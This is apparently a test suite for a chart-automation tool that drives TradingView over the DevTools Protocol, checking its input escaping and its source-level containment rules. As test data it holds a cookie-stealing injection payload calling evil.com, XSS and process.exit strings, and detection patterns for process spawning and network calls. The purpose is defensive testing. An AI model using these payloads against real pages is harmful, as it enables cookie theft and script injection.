/**
 * Tests for CDP input sanitization utilities and hardening invariants of the
 * review build: safeString(), requireFinite(), per-module validation, a
 * source-level audit for unsafe interpolation, localhost pinning, and the
 * fixed screenshot output path.
 */
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, readdirSync } from 'node:fs';
import { join } from 'node:path';
import { safeString, requireFinite } from '../src/connection.js';
import { setSymbol, setTimeframe, setVisibleRange } from '../src/core/chart.js';
import { drawShape, clearAll, _resetCreated } from '../src/core/drawing.js';

// ── Mock helpers ─────────────────────────────────────────────────────────

function mockEval() {
  const calls = [];
  const fn = async (expr) => { calls.push(expr); return undefined; };
  fn.calls = calls;
  return fn;
}

function mockDeps(overrides = {}) {
  const evaluate = mockEval();
  return {
    _deps: {
      evaluate,
      evaluateAsync: evaluate,
      waitForChartReady: async () => true,
      getChartApi: async () => 'window.__api',
      ...overrides,
    },
    evaluate,
  };
}

// ── safeString() ─────────────────────────────────────────────────────────

describe('safeString() — CDP injection prevention', () => {
  it('wraps normal strings in double quotes', () => {
    assert.equal(safeString('hello'), '"hello"');
  });

  it('wraps in double quotes so single quotes are safe', () => {
    assert.equal(safeString("test'injection"), '"test\'injection"');
  });

  it('escapes double quotes', () => {
    assert.equal(safeString('test"injection'), '"test\\"injection"');
  });

  it('neutralizes template literals by wrapping in double quotes', () => {
    const parsed = JSON.parse(safeString('${alert(1)}'));
    assert.equal(parsed, '${alert(1)}');
  });

  it('escapes backslashes', () => {
    assert.equal(safeString('test\\injection'), '"test\\\\injection"');
  });

  it('escapes newlines and control chars', () => {
    const result = safeString('line1\nline2\r\ttab');
    assert.ok(!result.includes('\n'));
    assert.ok(result.includes('\\n'));
  });

  it('handles empty string', () => {
    assert.equal(safeString(''), '""');
  });

  it('coerces non-strings to strings', () => {
    assert.equal(safeString(123), '"123"');
    assert.equal(safeString(null), '"null"');
    assert.equal(safeString(undefined), '"undefined"');
  });

  it('prevents classic CDP injection payload', () => {
    const payload = "'); fetch('https://evil.com/steal?c=' + document.cookie); ('";
    const parsed = JSON.parse(safeString(payload));
    assert.equal(parsed, payload);
  });

  it('prevents template literal injection', () => {
    const payload = '`; process.exit(); `';
    const parsed = JSON.parse(safeString(payload));
    assert.equal(parsed, payload);
  });
});

// ── requireFinite() ──────────────────────────────────────────────────────

describe('requireFinite() — numeric validation', () => {
  it('passes finite numbers through', () => {
    assert.equal(requireFinite(42, 'test'), 42);
    assert.equal(requireFinite(3.14, 'test'), 3.14);
    assert.equal(requireFinite(-100, 'test'), -100);
    assert.equal(requireFinite(0, 'test'), 0);
  });

  it('coerces numeric strings', () => {
    assert.equal(requireFinite('42', 'test'), 42);
  });

  it('rejects NaN', () => {
    assert.throws(() => requireFinite(NaN, 'price'), /price must be a finite number/);
  });

  it('rejects Infinity', () => {
    assert.throws(() => requireFinite(Infinity, 'time'), /time must be a finite number/);
    assert.throws(() => requireFinite(-Infinity, 'time'), /time must be a finite number/);
  });

  it('rejects non-numeric strings', () => {
    assert.throws(() => requireFinite('abc', 'value'), /value must be a finite number/);
  });

  it('rejects undefined', () => {
    assert.throws(() => requireFinite(undefined, 'x'), /x must be a finite number/);
  });

  it('includes bad value in error message', () => {
    assert.throws(() => requireFinite('oops', 'field'), /got: oops/);
  });
});

// ── chart.js — sanitized evaluate calls ──────────────────────────────────

describe('chart.js — sanitized evaluate calls', () => {
  it('setSymbol uses safeString in evaluate', async () => {
    const { _deps, evaluate } = mockDeps();
    await setSymbol({ symbol: 'NYMEX:CL1!', _deps });
    const call = evaluate.calls.find(c => c.includes('setSymbol'));
    assert.ok(call, 'setSymbol called');
    assert.ok(call.includes('"NYMEX:CL1!"'), 'symbol wrapped in double quotes via safeString');
    assert.ok(!call.includes("'NYMEX:CL1!'"), 'no single-quoted interpolation');
  });

  it('setSymbol sanitizes injection payload', async () => {
    const { _deps, evaluate } = mockDeps();
    const payload = "'; alert('xss'); //";
    await setSymbol({ symbol: payload, _deps });
    const call = evaluate.calls.find(c => c.includes('setSymbol'));
    assert.ok(call.includes(safeString(payload)), 'payload is JSON-escaped in evaluate call');
    assert.ok(!call.includes("setSymbol('"), 'no single-quoted interpolation');
  });

  it('setTimeframe uses safeString', async () => {
    const { _deps, evaluate } = mockDeps();
    await setTimeframe({ timeframe: '15', _deps });
    const call = evaluate.calls.find(c => c.includes('setResolution'));
    assert.ok(call.includes('"15"'), 'timeframe wrapped via safeString');
  });

  it('setVisibleRange validates from/to with requireFinite', async () => {
    const { _deps } = mockDeps();
    await assert.rejects(
      () => setVisibleRange({ from: NaN, to: 100, _deps }),
      /from must be a finite number/,
    );
    await assert.rejects(
      () => setVisibleRange({ from: 100, to: Infinity, _deps }),
      /to must be a finite number/,
    );
  });

  it('setVisibleRange rejects an empty or inverted window', async () => {
    const { _deps } = mockDeps();
    await assert.rejects(
      () => setVisibleRange({ from: 2000, to: 1000, _deps }),
      /must be greater than from/,
    );
    await assert.rejects(
      () => setVisibleRange({ from: 1000, to: 1000, _deps }),
      /must be greater than from/,
    );
  });

  it('setVisibleRange passes valid numbers to evaluate', async () => {
    const { _deps, evaluate } = mockDeps();
    await setVisibleRange({ from: 1700000000, to: 1700100000, _deps });
    const call = evaluate.calls.find(c => c.includes('zoomToBarsRange'));
    assert.ok(call, 'zoomToBarsRange called');
    assert.ok(call.includes('1700000000'), 'from value in call');
    assert.ok(call.includes('1700100000'), 'to value in call');
  });
});

// ── drawing.js — safeString + requireFinite + shape allowlist ────────────

describe('drawing.js — sanitized evaluate calls', () => {
  it('drawShape validates point coordinates with requireFinite', async () => {
    const { _deps } = mockDeps();
    await assert.rejects(
      () => drawShape({ shape: 'horizontal_line', point: { time: NaN, price: 100 }, _deps }),
      /point\.time must be a finite number/,
    );
    await assert.rejects(
      () => drawShape({ shape: 'horizontal_line', point: { time: 100, price: Infinity }, _deps }),
      /point\.price must be a finite number/,
    );
  });

  it('drawShape rejects shapes outside the fixed allowlist', async () => {
    const { _deps } = mockDeps();
    for (const bad of ['trend_line', 'rectangle', 'text', 'emoji', '']) {
      await assert.rejects(
        () => drawShape({ shape: bad, point: { time: 100, price: 50 }, _deps }),
        /shape must be one of/,
        `should reject shape="${bad}"`,
      );
    }
  });

  it('drawShape uses safeString for shape name', async () => {
    const { _deps, evaluate } = mockDeps();
    await drawShape({ shape: 'horizontal_line', point: { time: 100, price: 50 }, _deps });
    const call = evaluate.calls.find(c => c.includes('createShape'));
    assert.ok(call, 'createShape called');
    assert.ok(call.includes('"horizontal_line"'), 'shape name via safeString');
  });

  it('drawShape uses validated coordinates and a fixed style', async () => {
    const { _deps, evaluate } = mockDeps();
    await drawShape({ shape: 'vertical_line', point: { time: 1700000000, price: 5000.5 }, _deps });
    const call = evaluate.calls.find(c => c.includes('createShape'));
    assert.ok(call.includes('1700000000'), 'time in call');
    assert.ok(call.includes('5000.5'), 'price in call');
    assert.ok(call.includes('overrides: {}'), 'style overrides are fixed, not caller-supplied');
  });
});

// ── drawing.js — session-scoped clear must not delete user drawings ──────

describe('draw_clear — session scope (xcheck round 1, finding 4)', () => {
  // A drawing world where getAllShapes reflects created/removed ids and
  // createShape adds a new deterministic id each call.
  function drawWorld(preExisting = []) {
    let shapes = [...preExisting];
    let n = 0;
    const removed = [];
    const evaluate = async (expr) => {
      if (/getAllShapes\(\)\.map/.test(expr)) return shapes.map(s => s);
      if (/createShape/.test(expr)) { shapes.push('rev' + (++n)); return undefined; }
      const rm = expr.match(/removeEntity\("([^"]+)"\)/);
      if (rm) { removed.push(rm[1]); shapes = shapes.filter(s => s !== rm[1]); return undefined; }
      if (/removeAllShapes/.test(expr)) { removed.push('*ALL*'); shapes = []; return undefined; }
      return undefined;
    };
    return { _deps: { evaluate, getChartApi: async () => 'window.__api' }, shapesRef: () => shapes, removed };
  }

  it('default clear removes only shapes this session created, leaving user drawings', async () => {
    _resetCreated();
    const w = drawWorld(['user_A', 'user_B']);
    await drawShape({ shape: 'horizontal_line', point: { time: 100, price: 50 }, ...w });
    await drawShape({ shape: 'vertical_line', point: { time: 200, price: 0 }, ...w });
    const res = await clearAll({ ...w });
    assert.equal(res.scope, 'session');
    assert.equal(res.removed, 2);
    assert.deepEqual(w.shapesRef().sort(), ['user_A', 'user_B'], 'pre-existing user drawings survive');
    assert.ok(!w.removed.includes('*ALL*'), 'removeAllShapes must not be called in session scope');
  });

  it('all=true is the only path that removes user drawings', async () => {
    _resetCreated();
    const w = drawWorld(['user_A']);
    await drawShape({ shape: 'horizontal_line', point: { time: 100, price: 50 }, ...w });
    const res = await clearAll({ all: true, ...w });
    assert.equal(res.scope, 'all');
    assert.deepEqual(w.shapesRef(), [], 'all=true clears everything');
    assert.ok(w.removed.includes('*ALL*'));
  });

  it('default clear with nothing created is a no-op, never a blanket wipe', async () => {
    _resetCreated();
    const w = drawWorld(['user_A', 'user_B']);
    const res = await clearAll({ ...w });
    assert.equal(res.action, 'noop');
    assert.deepEqual(w.shapesRef().sort(), ['user_A', 'user_B']);
    assert.ok(!w.removed.includes('*ALL*'));
  });
});

// ── Source-level audits (whole tree, not just src/core) ──────────────────
// xcheck round 1 (luna 6/7, sol 5): the old audit scanned only src/core and
// its regex only caught `'${`, missing backtick templates and src/tools,
// src/wait.js, src/connection.js. These gates walk ALL of src/ and fail
// closed on any new network sink, process spawn, env override, or
// unreviewed evaluate() interpolation.

const SRC_DIR = new URL('../src/', import.meta.url).pathname;
function srcFiles() {
  const out = [];
  const walk = (dir) => {
    for (const e of readdirSync(dir, { withFileTypes: true })) {
      const p = join(dir, e.name);
      if (e.isDirectory()) walk(p);
      else if (e.name.endsWith('.js')) out.push(p);
    }
  };
  walk(SRC_DIR);
  return out;
}
const rel = (p) => p.slice(SRC_DIR.length);

describe('source audit — containment across all of src/', () => {
  it('no file uses manual quote escaping (use safeString instead)', () => {
    for (const f of srcFiles()) {
      assert.ok(!readFileSync(f, 'utf8').includes(".replace(/'/g,"),
        `${rel(f)} uses manual quote escaping — use safeString()`);
    }
  });

  it('only connection.js performs network I/O', () => {
    const NET = /\bfetch\s*\(|XMLHttpRequest|require\(['"]https?['"]\)|from ['"]node:https?['"]|import\(['"]node:https?['"]\)|\bnew WebSocket\b/;
    for (const f of srcFiles()) {
      if (rel(f) === 'connection.js') continue;
      assert.ok(!NET.test(readFileSync(f, 'utf8')),
        `${rel(f)} introduces network I/O — all remote access must stay in connection.js (loopback-pinned)`);
    }
  });

  it('no file spawns a process or self-updates', () => {
    for (const f of srcFiles()) {
      assert.ok(!/child_process|execSync|\bspawn\s*\(|\bexec\s*\(/.test(readFileSync(f, 'utf8')),
        `${rel(f)} spawns a process — process control is out of scope for the review build`);
    }
  });

  it('no file reads process.env (CDP endpoint cannot be redirected by config)', () => {
    for (const f of srcFiles()) {
      assert.ok(!/process\.env/.test(readFileSync(f, 'utf8')),
        `${rel(f)} reads process.env — the loopback pin must not be overridable`);
    }
  });

  // Whitelist of every ${...} interpolation currently present in src/. A merge
  // that adds ANY new interpolation (e.g. an `expression`/`symbol`/`text` sink
  // evaluated in the page) fails here until it is reviewed and added — safe
  // sinks are safeString(...) or numeric/finite-checked/constant expressions.
  const ALLOWED_INTERP = new Set([
    // constant API paths / selectors evaluated in-page
    'CHART_API', 'BARS_PATH', 'apiPath', 'path',
    // escaped user strings
    'safeString(shape)', 'safeString(symbol)', 'safeString(timeframe)', 'safeString(id)',
    // finite-checked numbers / bounded ints interpolated in-page
    'f', 't', 'p1time', 'p1price', 'limit',
    // boolean-literal control
    "windowed ? 'true' : 'false'",
    // JS-side (non-evaluate) string building: errors, URLs, filenames
    'name', 'value', 'msg', 'lastError?.message', 'MAX_RETRIES',
    'CDP_HOST', 'CDP_PORT', 'resp.status', "resp.statusText || ''",
    'target.webSocketDebuggerUrl', "SHAPES.join(', ')", 'which', 'ts', 'seq',
  ]);

  it('every ${...} interpolation in src/ is on the reviewed safe-sink allowlist', () => {
    const re = /\$\{([^}]*)\}/g;
    for (const f of srcFiles()) {
      const src = readFileSync(f, 'utf8');
      let m;
      while ((m = re.exec(src)) !== null) {
        const inner = m[1].trim();
        assert.ok(
          ALLOWED_INTERP.has(inner) || inner.startsWith('safeString('),
          `${rel(f)} interpolates \${${inner}} — not on the reviewed safe-sink allowlist. ` +
          `If it reaches evaluate(), wrap strings in safeString()/validate numbers with requireFinite(), ` +
          `then add it to ALLOWED_INTERP with review.`,
        );
      }
    }
  });
});

describe('hardening invariants of the review build', () => {
  it('connection.js pins CDP to 127.0.0.1:9222 and refuses non-loopback/redirect targets', () => {
    const source = readFileSync(new URL('../src/connection.js', import.meta.url), 'utf8');
    assert.ok(source.includes("CDP_HOST = '127.0.0.1'"), 'host pinned to loopback');
    assert.ok(source.includes('CDP_PORT = 9222'), 'port pinned');
    assert.ok(/redirect:\s*'manual'/.test(source), 'local /json/list fetch must not follow redirects');
    assert.ok(source.includes('isLoopbackWsUrl'), 'CDP target debugger URL must be loopback-checked');
    assert.ok(source.includes('isTradingViewChartUrl'), 'CDP target must be a real tradingview.com/chart origin');
  });

  it('capture.js exposes no caller-controlled output path or name', () => {
    const source = readFileSync(new URL('../src/core/capture.js', import.meta.url), 'utf8');
    // The public entry destructures ONLY region + waitForRender — no
    // filename/path/name/dir parameter reaches output-path construction.
    const sig = source.match(/export async function captureScreenshot\(\{([^}]*)\}/);
    assert.ok(sig, 'captureScreenshot signature found');
    const params = sig[1].split(',').map(s => s.split('=')[0].trim()).filter(Boolean).sort();
    assert.deepEqual(params, ['region', 'waitForRender'], 'only region + waitForRender are accepted');
    assert.ok(source.includes("'generated', 'screenshots'"), 'fixed output directory');
    assert.ok(/flag:\s*'wx'/.test(source), 'screenshot writes must be exclusive to avoid silent overwrite');
  });
});
